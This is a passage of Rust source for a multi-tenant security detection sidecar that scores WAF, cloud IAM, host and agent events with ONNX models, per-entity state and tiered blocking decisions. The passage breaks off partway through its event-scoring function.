#[derive(Clone, Serialize, Deserialize)]
struct TenantRegistry {
    map: HashMap<String, TenantStore>,
    order: VecDeque<String>,
}

impl TenantRegistry {
    fn new() -> Self {
        let mut map = HashMap::new();
        map.insert("default".to_string(), TenantStore::new());
        Self {
            map,
            order: VecDeque::new(),
        }
    }

    fn get_or_create(&mut self, tenant_id: &str) -> &mut TenantStore {
        if !self.map.contains_key(tenant_id) {
            while self.map.len() >= MAX_TENANTS {
                if let Some(old_t) = self.order.pop_front() {
                    if old_t != "default" {
                        self.map.remove(&old_t);
                        break;
                    }
                } else {
                    break;
                }
            }
            if tenant_id != "default" {
                self.order.push_back(tenant_id.to_string());
            }
            self.map.insert(tenant_id.to_string(), TenantStore::new());
        }
        self.map.get_mut(tenant_id).expect("tenant exists")
    }
}

struct PreparedContext {
    f_vec: Vec<f32>,
    dt_sec: f32,
    actor_state_prev: Vec<f32>,
    target_state_prev: Vec<f32>,
    target_dt: f32,
    prior_hi: u32,
    prev_ent_s: f32,
    is_al: bool,
    thr_off: f32,
    err_1m: usize,
}

struct OrtWorker {
    enc_sess: Session,
    step_sess: Session,
}

pub type StepStateOutputs = (Vec<f32>, Vec<f32>, Vec<f32>, Vec<f32>);

pub struct BastionSidecar {
    pub manifest: ModelManifest,
    pub precision: String,
    _env: Arc<ort::environment::Environment>,
    tokenizer: Tokenizer,
    pad_id: i64,
    detectors: CompiledDetectors,
    prefilter: Option<Stage1Prefilter>,
    workers: Vec<Mutex<OrtWorker>>,
    next_worker: std::sync::atomic::AtomicUsize,
    tenants: Mutex<TenantRegistry>,
    max_entities: usize,
    /// Lifetime of allowlist entries created through feedback; `<= 0` keeps them until removed.
    pub allowlist_ttl_sec: f64,
    /// Per-tenant cap on allowlist entries created through feedback; `0` turns them off.
    pub allowlist_max_per_tenant: usize,
    pub total_events: std::sync::atomic::AtomicU64,
    pub fastpath_skips: std::sync::atomic::AtomicU64,
    pub auto_blocks: std::sync::atomic::AtomicU64,
    pub incident_pages: std::sync::atomic::AtomicU64,
    pub feedback_fp: std::sync::atomic::AtomicU64,
    pub feedback_tp: std::sync::atomic::AtomicU64,
    latencies_ms: Mutex<VecDeque<f64>>,
    hooks: Mutex<Option<Arc<HookDispatcher>>>,
}

fn sha256_path(path: &Path) -> Result<String> {
    let bytes = fs::read(path).with_context(|| format!("reading {:?}", path))?;
    let mut hasher = Sha256::new();
    hasher.update(&bytes);
    Ok(hex::encode(hasher.finalize()))
}

impl BastionSidecar {
    pub fn load(
        bundle_dir: &Path,
        precision: &str,
        intra_threads: usize,
        num_workers: usize,
        verify_sha256: bool,
        ort_dylib_path: Option<&Path>,
    ) -> Result<Self> {
        let manifest_path = bundle_dir.join("manifest.json");
        let manifest_str = fs::read_to_string(&manifest_path)
            .with_context(|| format!("failed reading manifest {:?}", manifest_path))?;
        let manifest: ModelManifest = serde_json::from_str(&manifest_str)?;

        if manifest.ctx_dim == 0 || manifest.ctx_dim > CONTEXT_FEATURE_DIM {
            return Err(anyhow!(
                "invalid manifest ctx_dim={} (expected 1..={})",
                manifest.ctx_dim,
                CONTEXT_FEATURE_DIM
            ));
        }
        if manifest.max_length == 0 || manifest.max_length > 2048 {
            return Err(anyhow!(
                "invalid manifest max_length={} (expected 1..=2048)",
                manifest.max_length
            ));
        }
        if manifest.embed_dim == 0 || manifest.num_heads == 0 || manifest.head_state_dim == 0 {
            return Err(anyhow!(
                "invalid manifest geometry: embed_dim={}, num_heads={}, head_state_dim={}",
                manifest.embed_dim,
                manifest.num_heads,
                manifest.head_state_dim
            ));
        }

        let enc_name = if precision == "int8" {
            &manifest.int8_encoder
        } else {
            &manifest.default_encoder
        };
        let enc_path = safe_bundle_path(bundle_dir, enc_name)?;
        let step_path = safe_bundle_path(bundle_dir, &manifest.state_step)?;
        let tok_path = safe_bundle_path(bundle_dir, &manifest.tokenizer)?;

        if verify_sha256 {
            for (name, path) in [
                (enc_name.as_str(), &enc_path),
                (manifest.state_step.as_str(), &step_path),
                (manifest.tokenizer.as_str(), &tok_path),
            ] {
                verify_manifest_sha256(&manifest, name, path)?;
            }
        }

        let mut tokenizer = Tokenizer::from_file(&tok_path)
            .map_err(|e| anyhow!("failed loading tokenizer {:?}: {}", tok_path, e))?;
        let _ = tokenizer.with_truncation(Some(tokenizers::TruncationParams {
            max_length: manifest.max_length,
            ..Default::default()
        }));
        let pad_id = tokenizer
            .token_to_id("[PAD]")
            .or_else(|| tokenizer.token_to_id("<pad>"))
            .unwrap_or(0) as i64;

        let resolved_dylib = std::env::var_os("ORT_DYLIB_PATH")
            .map(PathBuf::from)
            .or_else(|| ort_dylib_path.map(|p| p.to_path_buf()))
            .or_else(resolve_default_ort_dylib);
        let env = shared_ort_env(resolved_dylib)?;

        let n_w = num_workers.max(1);
        let mut workers = Vec::with_capacity(n_w);
        for _ in 0..n_w {
            let enc_sess = Session::builder(&env)
                .map_err(|e| anyhow!("{}", e))?
                .with_optimization_level(GraphOptimizationLevel::All)
                .map_err(|e| anyhow!("{}", e))?
                .with_intra_threads(intra_threads.max(1))
                .map_err(|e| anyhow!("{}", e))?
                .with_inter_threads(1)
                .map_err(|e| anyhow!("{}", e))?
                .commit_from_file(&enc_path)
                .map_err(|e| anyhow!("failed loading encoder {:?}: {}", enc_path, e))?;
            let step_sess = Session::builder(&env)
                .map_err(|e| anyhow!("{}", e))?
                .with_optimization_level(GraphOptimizationLevel::All)
                .map_err(|e| anyhow!("{}", e))?
                .with_intra_threads(1)
                .map_err(|e| anyhow!("{}", e))?
                .with_inter_threads(1)
                .map_err(|e| anyhow!("{}", e))?
                .commit_from_file(&step_path)
                .map_err(|e| anyhow!("failed loading state step {:?}: {}", step_path, e))?;
            workers.push(Mutex::new(OrtWorker { enc_sess, step_sess }));
        }

        let prefilter = if let Some(ref pf_name) = manifest.stage1_prefilter {
            let pf_path = safe_bundle_path(bundle_dir, pf_name)?;
            if !pf_path.exists() {
                return Err(anyhow!(
                    "manifest declares stage1_prefilter '{}' but file is missing at {:?}",
                    pf_name,
                    pf_path
                ));
            }
            if verify_sha256 {
                verify_manifest_sha256(&manifest, pf_name, &pf_path)?;
            }
            Some(Stage1Prefilter::load(&pf_path, manifest.prefilter_safe_threshold)?)
        } else {
            None
        };

        let sc = Self {
            manifest,
            precision: precision.to_string(),
            _env: env,
            tokenizer,
            pad_id,
            detectors: CompiledDetectors::new(),
            prefilter,
            workers,
            next_worker: std::sync::atomic::AtomicUsize::new(0),
            tenants: Mutex::new(TenantRegistry::new()),
            max_entities: 100_000,
            allowlist_ttl_sec: DEFAULT_ALLOWLIST_TTL_SEC,
            allowlist_max_per_tenant: DEFAULT_ALLOWLIST_MAX_PER_TENANT,
            total_events: std::sync::atomic::AtomicU64::new(0),
            fastpath_skips: std::sync::atomic::AtomicU64::new(0),
            auto_blocks: std::sync::atomic::AtomicU64::new(0),
            incident_pages: std::sync::atomic::AtomicU64::new(0),
            feedback_fp: std::sync::atomic::AtomicU64::new(0),
            feedback_tp: std::sync::atomic::AtomicU64::new(0),
            latencies_ms: Mutex::new(VecDeque::with_capacity(1024)),
            hooks: Mutex::new(None),
        };
        // Pre-warm EVERY worker session's ONNX Runtime arenas and thread pools directly at startup.
        let warm_bucket = sc.pick_bucket(8).clamp(16, 64);
        let warm_ids = vec![sc.pad_id; warm_bucket];
        let mut warm_mask = vec![0i64; warm_bucket];
        warm_mask[0] = 1;
        let state_elems = sc.manifest.num_heads * sc.manifest.head_state_dim;
        for w_lock in &sc.workers {
            let mut w = lock_unpoisoned(w_lock);
            let ids_t = Tensor::from_array(([1usize, warm_bucket], warm_ids.clone()))?;
            let mask_t = Tensor::from_array(([1usize, warm_bucket], warm_mask.clone()))?;
            let _ = w.enc_sess.run(ort::inputs![
                "input_ids" => ids_t,
                "attention_mask" => mask_t,
            ])?;
            let u_ten = Tensor::from_array(([1usize, sc.manifest.embed_dim], vec![0.0f32; sc.manifest.embed_dim]))?;
            let f_ten = Tensor::from_array(([1usize, sc.manifest.ctx_dim], vec![0.0f32; sc.manifest.ctx_dim]))?;
            let dt_ten = Tensor::from_array(([1usize], vec![0.0f32]))?;
            let st_ten = Tensor::from_array((
                [1usize, sc.manifest.num_heads, sc.manifest.head_state_dim],
                vec![0.0f32; state_elems],
            ))?;
            let zb_ten = Tensor::from_array(([1usize], vec![-3.0f32]))?;
            let _ = w.step_sess.run(ort::inputs![
                "u_t" => u_ten,
                "f_t" => f_ten,
                "dt_t" => dt_ten,
                "state_prev" => st_ten,
                "z_base_t" => zb_ten,
            ])?;
        }
        Ok(sc)
    }

    pub fn attach_hooks(&self, dispatcher: Arc<HookDispatcher>) {
        *lock_unpoisoned(&self.hooks) = Some(dispatcher);
    }

    pub async fn shutdown_hooks(&self, timeout: Duration) {
        let dispatcher = lock_unpoisoned(&self.hooks).clone();
        if let Some(d) = dispatcher {
            d.shutdown_and_flush(timeout).await;
        }
    }

    pub fn hooks_status_json(&self) -> serde_json::Value {
        let dispatcher = lock_unpoisoned(&self.hooks).clone();
        match dispatcher {
            Some(d) => d.status_json(),
            None => HookDispatcher::empty().status_json(),
        }
    }

    pub fn emit_test_hook(&self, hook_name: Option<&str>, tenant_id: &str) -> serde_json::Value {
        let dispatcher = lock_unpoisoned(&self.hooks).clone();
        match dispatcher {
            Some(d) => d.emit_test(hook_name, tenant_id),
            None => serde_json::json!({"status": "no_hooks_configured", "dispatched_hooks": 0}),
        }
    }

    fn emit_decision_hook(&self, decision: &ScoreDecision) {
        let dispatcher = lock_unpoisoned(&self.hooks).clone();
        if let Some(d) = dispatcher {
            d.emit(decision);
        }
    }

    fn record_latency(&self, latency_ms: f64) {
        let mut lats = lock_unpoisoned(&self.latencies_ms);
        if lats.len() == 1024 {
            lats.pop_front();
        }
        lats.push_back(latency_ms);
    }

    fn pick_bucket(&self, max_tok_len: usize) -> usize {
        for &b in &self.manifest.fixed_buckets {
            if max_tok_len <= b {
                return b;
            }
        }
        self.manifest.max_length
    }

    fn acquire_worker(&self) -> std::sync::MutexGuard<'_, OrtWorker> {
        let n = self.workers.len();
        let start = self
            .next_worker
            .fetch_add(1, std::sync::atomic::Ordering::Relaxed)
            % n;
        for off in 0..n {
            if let Ok(guard) = self.workers[(start + off) % n].try_lock() {
                return guard;
            }
        }
        lock_unpoisoned(&self.workers[start])
    }

    pub fn encode_batch_raw(&self, texts: &[String]) -> Result<(Vec<f32>, Vec<f32>, usize)> {
        self.encode_batch_raw_capped(texts, self.manifest.max_length)
    }

    pub fn encode_batch_raw_capped(
        &self,
        texts: &[String],
        max_tokens: usize,
    ) -> Result<(Vec<f32>, Vec<f32>, usize)> {
        let cap = max_tokens.min(self.manifest.max_length).max(16);
        let bsz = texts.len();
        let mut encs = Vec::with_capacity(bsz);
        let mut max_len = 1usize;
        for t in texts {
            let enc = self
                .tokenizer
                .encode(t.as_str(), true)
                .map_err(|e| anyhow!("tokenize error: {}", e))?;
            max_len = max_len.max(enc.len().min(cap));
            encs.push(enc);
        }
        let bucket = self.pick_bucket(max_len).min(cap);
        let mut ids = vec![self.pad_id; bsz * bucket];
        let mut mask = vec![0i64; bsz * bucket];
        for (i, e) in encs.iter().enumerate() {
            let e_ids = e.get_ids();
            let e_mask = e.get_attention_mask();
            let n = e_ids.len().min(bucket);
            let off = i * bucket;
            for j in 0..n {
                ids[off + j] = e_ids[j] as i64;
                mask[off + j] = e_mask[j] as i64;
            }
            // Preserve trailing [SEP]/EOS token when truncating to cap < manifest.max_length!
            if e_ids.len() > bucket && n > 1 {
                ids[off + n - 1] = *e_ids.last().unwrap() as i64;
            }
        }
        let ids_t = Tensor::from_array(([bsz, bucket], ids))?;
        let mask_t = Tensor::from_array(([bsz, bucket], mask))?;

        let mut worker = self.acquire_worker();
        let outputs = worker.enc_sess.run(ort::inputs![
            "input_ids" => ids_t,
            "attention_mask" => mask_t,
        ])?;
        let (_, emb_slice) = outputs["event_emb"].try_extract_tensor::<f32>()?;
        let (_, zb_slice) = outputs["base_logit"].try_extract_tensor::<f32>()?;
        Ok((emb_slice.to_vec(), zb_slice.to_vec(), bucket))
    }

    fn encode_pretokenized_batch(
        &self,
        encs: &[tokenizers::Encoding],
        max_tokens: usize,
    ) -> Result<(Vec<f32>, Vec<f32>, usize)> {
        let cap = max_tokens.min(self.manifest.max_length).max(16);
        let bsz = encs.len();
        let mut max_len = 1usize;
        for e in encs {
            max_len = max_len.max(e.len().min(cap));
        }
        let bucket = self.pick_bucket(max_len).min(cap);
        let mut ids = vec![self.pad_id; bsz * bucket];
        let mut mask = vec![0i64; bsz * bucket];
        for (i, e) in encs.iter().enumerate() {
            let e_ids = e.get_ids();
            let e_mask = e.get_attention_mask();
            let n = e_ids.len().min(bucket);
            let off = i * bucket;
            for j in 0..n {
                ids[off + j] = e_ids[j] as i64;
                mask[off + j] = e_mask[j] as i64;
            }
            if e_ids.len() > bucket && n > 1 {
                ids[off + n - 1] = *e_ids.last().unwrap() as i64;
            }
        }
        let ids_t = Tensor::from_array(([bsz, bucket], ids))?;
        let mask_t = Tensor::from_array(([bsz, bucket], mask))?;

        let mut worker = self.acquire_worker();
        let outputs = worker.enc_sess.run(ort::inputs![
            "input_ids" => ids_t,
            "attention_mask" => mask_t,
        ])?;
        let (_, emb_slice) = outputs["event_emb"].try_extract_tensor::<f32>()?;
        let (_, zb_slice) = outputs["base_logit"].try_extract_tensor::<f32>()?;
        Ok((emb_slice.to_vec(), zb_slice.to_vec(), bucket))
    }

    pub fn step_state_raw(
        &self,
        bsz: usize,
        u_t: Vec<f32>,
        f_t: Vec<f32>,
        dt_t: Vec<f32>,
        state_prev: Vec<f32>,
        z_base_t: Vec<f32>,
    ) -> Result<StepStateOutputs> {
        let ctx_dim = self.manifest.ctx_dim;
        let d = self.manifest.embed_dim;
        let h = self.manifest.num_heads;
        let hs = self.manifest.head_state_dim;

        let u_ten = Tensor::from_array(([bsz, d], u_t))?;
        let f_ten = Tensor::from_array(([bsz, ctx_dim], f_t))?;
        let dt_ten = Tensor::from_array(([bsz], dt_t))?;
        let st_ten = Tensor::from_array(([bsz, h, hs], state_prev))?;
        let zb_ten = Tensor::from_array(([bsz], z_base_t))?;

        let mut worker = self.acquire_worker();
        let outputs = worker.step_sess.run(ort::inputs![
            "u_t" => u_ten,
            "f_t" => f_ten,
            "dt_t" => dt_ten,
            "state_prev" => st_ten,
            "z_base_t" => zb_ten,
        ])?;
        let (_, ev_l) = outputs["event_logit"].try_extract_tensor::<f32>()?;
        let (_, ent_l) = outputs["entity_logit"].try_extract_tensor::<f32>()?;
        let (_, stg_l) = outputs["stage_logits"].try_extract_tensor::<f32>()?;
        let (_, st_next) = outputs["next_state"].try_extract_tensor::<f32>()?;
        Ok((ev_l.to_vec(), ent_l.to_vec(), stg_l.to_vec(), st_next.to_vec()))
    }

    fn handle_stage1_syntax_hit(
        &self,
        req: &ScoreEventRequest,
        surface: String,
        target_id: String,
        syntax_evidence: String,
        now_ts: f64,
        latency_ms: f64,
    ) -> ScoreDecision {
        let state_elems = self.manifest.num_heads * self.manifest.head_state_dim;
        let (is_al, top_evidence) = {
            let mut reg = lock_unpoisoned(&self.tenants);
            let tenant = reg.get_or_create(&req.tenant_id);
            let is_al = tenant.is_allowlisted(&req.entity_id, wall_clock_secs());
            if is_al {
                (true, Vec::new())
            } else {
                let slot = tenant.touch_actor(&req.entity_id, state_elems, now_ts, self.max_entities);
                slot.last_ts = now_ts;
                slot.high_hits = slot.high_hits.saturating_add(1);
                slot.last_ent_score = 6.0;
                slot.evidence.push(EvidenceItem {
                    ts: now_ts,
                    surface: surface.clone(),
                    event_score: 6.0,
                    entity_score: 6.0,
                    delta_score: 6.0,
                    top_stage: "initial_access".to_string(),
                    syntax_evidence: syntax_evidence.clone(),
                });
                slot.evidence.truncate(5);
                (false, slot.evidence.iter().take(3).cloned().collect())
            }
        };
        let tier = if is_al { "allowlisted" } else { "auto_block" }.to_string();
        self.total_events
            .fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        if tier == "auto_block" {
            self.auto_blocks
                .fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        }
        self.record_latency(latency_ms);
        let decision = ScoreDecision {
            tenant_id: req.tenant_id.clone(),
            entity_id: req.entity_id.clone(),
            target_id,
            ts: now_ts,
            dt_sec: 0.0,
            surface,
            tier,
            event_score: 6.0,
            entity_score: 6.0,
            target_entity_score: 6.0,
            base_score: 6.0,
            syntax_hit: true,
            syntax_evidence,
            active_stages: vec![("initial_access".to_string(), 0.99)],
            latency_ms,
            top_evidence,
        };
        self.emit_decision_hook(&decision);
        decision
    }

    #[allow(clippy::too_many_arguments)]
    fn prepare_context_in_tenant(
        &self,
        tenant: &mut TenantStore,
        req: &ScoreEventRequest,
        canon: &str,
        surface: &str,
        target_id: &str,
        syntax_flags: &[f32; 8],
        sql_in_prose: bool,
        now_ts: f64,
    ) -> PreparedContext {
        let state_elems = self.manifest.num_heads * self.manifest.head_state_dim;
        let is_al = tenant.is_allowlisted(&req.entity_id, wall_clock_secs());
        let thr_off = *tenant.threshold_offsets.get(surface).unwrap_or(&0.0);

        let slot = tenant.touch_actor(&req.entity_id, state_elems, now_ts, self.max_entities);
        let dt = (now_ts - slot.last_ts).max(0.0) as f32;
        let prev_err = slot.last_was_err;
        slot.last_ts = now_ts;

        let mut f = [0.0f32; CONTEXT_FEATURE_DIM];
        f[..8].copy_from_slice(syntax_flags);

        let is_denied = self.detectors.denied_re.is_match(canon)
            || matches!(req.http_status, Some(401) | Some(403));
        let is_4xx = matches!(req.http_status, Some(400..=499)) || is_denied;
        let is_5xx = matches!(req.http_status, Some(500..=599));
        let is_2xx = matches!(req.http_status, Some(200..=299))
            || (canon.contains("status=Success") && !is_denied);
        let is_priv = self.detectors.priv_re.is_match(canon);
        f[8] = if is_2xx { 1.0 } else { 0.0 };
        f[9] = if is_4xx { 1.0 } else { 0.0 };
        f[10] = if is_5xx { 1.0 } else { 0.0 };
        f[11] = if is_denied { 1.0 } else { 0.0 };
        f[12] = if is_priv { 1.0 } else { 0.0 };
        f[13] = if prev_err && is_2xx { 1.0 } else { 0.0 };
        slot.last_was_err = is_4xx || is_5xx || is_denied;

        let surf_idx = match surface {
            "http_waf" => 14,
            "cloud_iam" => 15,
            "host_ebpf" => 16,
            "mcp_agent" => 17,
            _ => 15,
        };
        f[surf_idx] = 1.0;

        let age_days = ((now_ts - slot.first_ts).max(0.0) / 86400.0) as f32;
        f[18] = 0.0;
        f[19] = 1.0 / (1.0 + 0.5 * (slot.win_events.len() as f32));
        f[20] = ((1.0 + age_days).ln() / 5.5).min(1.0);
        f[21] = if self.detectors.auto_role_re.is_match(&req.entity_role)
            || req.route_expected_prose
            || sql_in_prose
        {
            1.0
        } else {
            0.0
        };
        f[22] = req.asset_criticality.clamp(0.0, 1.0);

        f[23] = ((1.0 + dt).ln() / 8.0).min(1.0);
        f[24] = if dt > 0.0 && dt < 2.0 { 1.0 } else { 0.0 };
        f[25] = if (10.0..=60.0).contains(&dt) { 1.0 } else { 0.0 };
        f[26] = if dt > 300.0 { 1.0 } else { 0.0 };
        f[27] = if self.detectors.egress_re.is_match(canon) { 1.0 } else { 0.0 };

        let cur_op = self
            .detectors
            .op_re
            .captures(canon)
            .map(|c| c[1].to_string())
            .unwrap_or_default();
        let cutoff_15m = now_ts - 900.0;
        let cutoff_1m = now_ts - 60.0;
        while let Some(front) = slot.win_events.front() {
            if front.0 < cutoff_15m {
                slot.win_events.pop_front();
            } else {
                break;
            }
        }
        let prior_err_15m = slot.win_events.iter().filter(|x| x.3).count();
        let prior_err_ops: HashSet<&str> = slot
            .win_events
            .iter()
            .filter(|x| x.3 && !x.1.is_empty())
            .map(|x| x.1.as_str())
            .collect();
        let rec2priv = prior_err_15m >= 2 && prior_err_ops.len() >= 2 && is_priv && is_2xx;
        if slot.win_events.len() == 64 {
            slot.win_events.pop_front();
        }
        slot.win_events.push_back((
            now_ts,
            cur_op.clone(),
            target_id.to_string(),
            is_denied,
            is_priv,
        ));

        let cnt_15m = slot.win_events.len() as f32;
        let cnt_1m = slot.win_events.iter().filter(|x| x.0 >= cutoff_1m).count() as f32;
        let uniq_ops_len = slot
            .win_events
            .iter()
            .filter(|x| !x.1.is_empty())
            .map(|x| x.1.as_str())
            .collect::<HashSet<&str>>()
            .len();
        let uniq_tgts_len = slot
            .win_events
            .iter()
            .filter(|x| !x.2.starts_with("surface:"))
            .map(|x| x.2.as_str())
            .collect::<HashSet<&str>>()
            .len();
        let err_15m = slot.win_events.iter().filter(|x| x.3).count() as f32;
        let err_1m = slot
            .win_events
            .iter()
            .filter(|x| x.3 && x.0 >= cutoff_1m)
            .count();
        let priv_15m = slot.win_events.iter().filter(|x| x.4).count() as f32;

        let burst = ((cnt_1m - slot.ewma_rate_1m) / (1.0 + slot.ewma_rate_1m)).max(0.0);
        slot.ewma_rate_1m = if slot.ewma_rate_1m > 0.0 {
            0.85 * slot.ewma_rate_1m + 0.15 * cnt_1m
        } else {
            cnt_1m
        };

        let prev_op_owned = slot.last_op.clone();
        if !cur_op.is_empty() {
            slot.last_op = cur_op.clone();
        }
        let prior_hi = slot.high_hits;
        let prev_ent_s = slot.last_ent_score;
        let mut a_st = slot.state_f32();

        let trans_rarity = if !prev_op_owned.is_empty() && !cur_op.is_empty() && prev_op_owned != cur_op {
            tenant.record_transition(format!("{}->{}", prev_op_owned, cur_op))
        } else {
            0.0
        };

        f[28] = ((1.0 + cnt_1m).ln() / 4.5).min(1.0);
        f[29] = ((1.0 + cnt_15m).ln() / 5.5).min(1.0);
        f[30] = (burst / 5.0).min(1.0);
        f[31] = ((1.0 + uniq_ops_len as f32).ln() / 3.2).min(1.0);
        f[32] = ((1.0 + uniq_tgts_len as f32).ln() / 3.5).min(1.0);
        f[33] = err_15m / cnt_15m.max(1.0);
        f[34] = if rec2priv { 1.0 } else { 0.0 };
        f[35] = trans_rarity;
        f[36] = ((1.0 + priv_15m).ln() / 3.2).min(1.0);

        let t_st: Vec<f32> = match tenant.targets.get(target_id) {
            Some(v) => v.iter().map(|x| x.to_f32()).collect(),
            None => vec![0.0f32; state_elems],
        };
        let t_dt = tenant.record_target_ts(target_id, now_ts);

        if target_id.starts_with("pod:") || target_id.starts_with("host:") || target_id.starts_with("res:") {
            let hs = self.manifest.head_state_dim;
            for h_i in 0..self.manifest.num_heads {
                let base = h_i * hs;
                for r_i in 208..hs {
                    if t_st[base + r_i] > a_st[base + r_i] {
                        a_st[base + r_i] = t_st[base + r_i];
                    }
                }
            }
        }

        PreparedContext {
            f_vec: f[..self.manifest.ctx_dim].to_vec(),
            dt_sec: dt,
            actor_state_prev: a_st,
            target_state_prev: t_st,
            target_dt: t_dt,
            prior_hi,
            prev_ent_s,
            is_al,
            thr_off,
            err_1m,
        }
    }

    pub fn score_event(&self, req: &ScoreEventRequest) -> Result<ScoreDecision> {
        let t0 = Instant::now();
        let now_ts = req.ts.unwrap_or_else(|| {
            SystemTime::now()
                .duration_since(UNIX_EPOCH)
                .map(|d| d.as_secs_f64())
                .unwrap_or(0.0)
        });

        // Stage-0 Zero-Alloc Safe Fast-Path: provably clean static/GET HTTP requests bypass ONNX in ~1.5 us!
        if (req.surface == "http_waf" || req.surface == "auto")
            && is_strictly_safe_http_fastpath(&req.raw, req.http_status)
        {
            let path_seg = req
                .raw
                .split_whitespace()
                .nth(1)
                .unwrap_or("/");
            let clean_path = path_seg.split('?').next().unwrap_or(path_seg);
            let raw_target = req
                .target_id
                .clone()
                .filter(|t| !t.trim().is_empty())
                .unwrap_or_else(|| format!("route:{}", truncate_utf8(clean_path, 80)));
            let target_id = self.detectors.scrub_pii(&raw_target);
            let latency_ms = t0.elapsed().as_secs_f64() * 1000.0;
            self.total_events
                .fetch_add(1, std::sync::atomic::Ordering::Relaxed);
            self.fastpath_skips
                .fetch_add(1, std::sync::atomic::Ordering::Relaxed);
            return Ok(ScoreDecision {
                tenant_id: req.tenant_id.clone(),
                entity_id: req.entity_id.clone(),
                target_id,
                ts: now_ts,
                dt_sec: 0.0,
                surface: "http_waf".to_string(),
                tier: "allow".to_string(),
                event_score: -5.5,
                entity_score: -5.5,
                target_entity_score: -5.5,
                base_score: -5.5,
                syntax_hit: false,
                syntax_evidence: String::new(),
                active_stages: Vec::new(),
                latency_ms,
                top_evidence: Vec::new(),
            });
        }

        let canon = self.detectors.canonicalize(&req.raw);
        let surface = self.detectors.detect_surface(&canon, &req.surface);
        let target_id = self
            .detectors
            .extract_target(&canon, &surface, req.target_id.as_deref());
        let (syntax_flags, syntax_hit, syntax_evidence, sql_in_prose) =
            self.detectors
                .check_syntax(&req.raw, &canon, &surface, req.route_expected_prose);

        // Stage-1 Deterministic Lexical Fast-Path: proven HTTP exploits block immediately (~20 us),
        // defending against attack-flood CPU exhaustion while still updating entity state & hooks.
        if surface == "http_waf" && syntax_hit {
            let latency_ms = t0.elapsed().as_secs_f64() * 1000.0;
            return Ok(self.handle_stage1_syntax_hit(
                req,
                surface,
                target_id,
                syntax_evidence,
                now_ts,
                latency_ms,
            ));
        }

        // Stage-1.5 fast inline pre-filter: short-circuits clearly benign HTTP traffic
        // while escalating structured payloads and borderline requests to the ONNX event encoder.
        let pf_score_opt: Option<f32> = if surface == "http_waf" {
            self.prefilter.as_ref().map(|pf| pf.score_canon(&canon))
        } else {
            None
        };
        if let (Some(ref pf), Some(pf_score)) = (&self.prefilter, pf_score_opt) {
            if !matches!(req.http_status, Some(s) if s >= 400)
                && !is_stage15_exempt(&req.raw, &canon, pf_score)
                && pf_score < pf.safe_threshold
            {
                let latency_ms = t0.elapsed().as_secs_f64() * 1000.0;
                self.total_events
                    .fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                self.fastpath_skips
                    .fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                let sc = pf_score.min(-2.5);
                return Ok(ScoreDecision {
                    tenant_id: req.tenant_id.clone(),
                    entity_id: req.entity_id.clone(),
                    target_id,
                    ts: now_ts,
                    dt_sec: 0.0,
                    surface,
                    tier: "allow".to_string(),
                    event_score: sc,
                    entity_score: sc,
                    target_entity_score: sc,
                    base_score: sc,
                    syntax_hit: false,
                    syntax_evidence: String::new(),
                    active_stages: Vec::new(),
                    latency_ms,
                    top_evidence: Vec::new(),
                });
            }
        }

        let state_elems = self.manifest.num_heads * self.manifest.head_state_dim;
        let ctx = {
            let mut reg = lock_unpoisoned(&self.tenants);
            let tenant = reg.get_or_create(&req.tenant_id);
            self.prepare_context_in_tenant(
                tenant,
                req,
                &canon,
                &surface,
                &target_id,
                &syntax_flags,
                sql_in_prose,
                now_ts,
            )
        };

        let max_tok = if surface == "http_waf" {
            96
        } else {
            self.manifest.max_length
        };
        let (u_vec, zb_vec, _bucket) =
            self.encode_batch_raw_capped(std::slice::from_ref(&canon), max_tok)?;
        let base_score = zb_vec[0];

        let mut u2 = Vec::with_capacity(u_vec.len() * 2);
        u2.extend_from_slice(&u_vec);
        u2.extend_from_slice(&u_vec);
        let mut f2 = Vec::with_capacity(ctx.f_vec.len() * 2);
        f2.extend_from_slice(&ctx.f_vec);
        f2.extend_from_slice(&ctx.f_vec);
        let dt2 = vec![ctx.dt_sec, ctx.target_dt];
        let mut st2 = Vec::with_capacity(state_elems * 2);
        st2.extend_from_slice(&ctx.actor_state_prev);
        st2.extend_from_slice(&ctx.target_state_prev);
        let zb2 = vec![base_score, base_score];

        let (ev_s, ent_s, stg_s, st_next) = self.step_state_raw(2, u2, f2, dt2, st2, zb2)?;
        let event_score = ev_s[0];
        let actor_ent_score = ent_s[0];
        let target_ent_score = ent_s[1];

        let is_specific_asset =
            target_id.starts_with("pod:") || target_id.starts_with("host:") || target_id.starts_with("res:");
        let eff_ent_score = if is_specific_asset && (syntax_hit || event_score >= 0.0) {
            actor_ent_score.max(target_ent_score)
        } else {
            actor_ent_score
        };

        let mut active_stages: Vec<(String, f32)> = (0..NUM_STAGES)
            .filter_map(|i| {
                let p = 1.0 / (1.0 + (-stg_s[i].clamp(-20.0, 20.0)).exp());
                if p >= 0.45 {
                    Some((STAGE_NAMES[i].to_string(), (p * 1000.0).round() / 1000.0))
                } else {
                    None
                }
            })
            .collect();
        active_stages.sort_by(|a, b| b.1.partial_cmp(&a.1).unwrap_or(std::cmp::Ordering::Equal));
        active_stages.truncate(4);

        let is_benign_sql_prose = sql_in_prose && !syntax_hit;
        let is_cloud_audit_tamper = surface == "cloud_iam"
            && !canon.contains("status=Failure")
            && self.detectors.cloud_tamper_re.is_match(&canon);
        let is_http_auth_bruteforce = surface == "http_waf"
            && matches!(req.http_status, Some(401) | Some(403))
            && ctx.err_1m >= 10;
        let ent_thr = self.manifest.default_threshold.max(0.0) + ctx.thr_off;
        let is_borderline = eff_ent_score >= ent_thr && !is_benign_sql_prose;
        let neural_auto_block = self.should_neural_auto_block(
            &surface,
            is_benign_sql_prose,
            base_score,
            pf_score_opt,
            ctx.thr_off,
        );
        let syntax_evidence = if !syntax_hit && neural_auto_block {
            format!("neural:high_conf(z={:.2})", base_score)
        } else {
            syntax_evidence
        };
        let tier = if ctx.is_al {
            "allowlisted"
        } else if is_benign_sql_prose {
            "allow"
        } else if syntax_hit || neural_auto_block {
            "auto_block"
        } else if is_cloud_audit_tamper
            || is_http_auth_bruteforce
            || eff_ent_score >= ent_thr + 0.85
            || (is_borderline && ctx.prior_hi >= 1)
        {
            "incident_page"
        } else if is_borderline || event_score >= ent_thr - 1.0 {
            "verify"
        } else if event_score >= ent_thr - 2.0 {
            "watch"
        } else {
            "allow"
        }
        .to_string();

        let delta_s = eff_ent_score - ctx.prev_ent_s;
        let top_stage = active_stages
            .first()
            .map(|x| x.0.clone())
            .unwrap_or_else(|| "none".to_string());

        let top_evidence = {
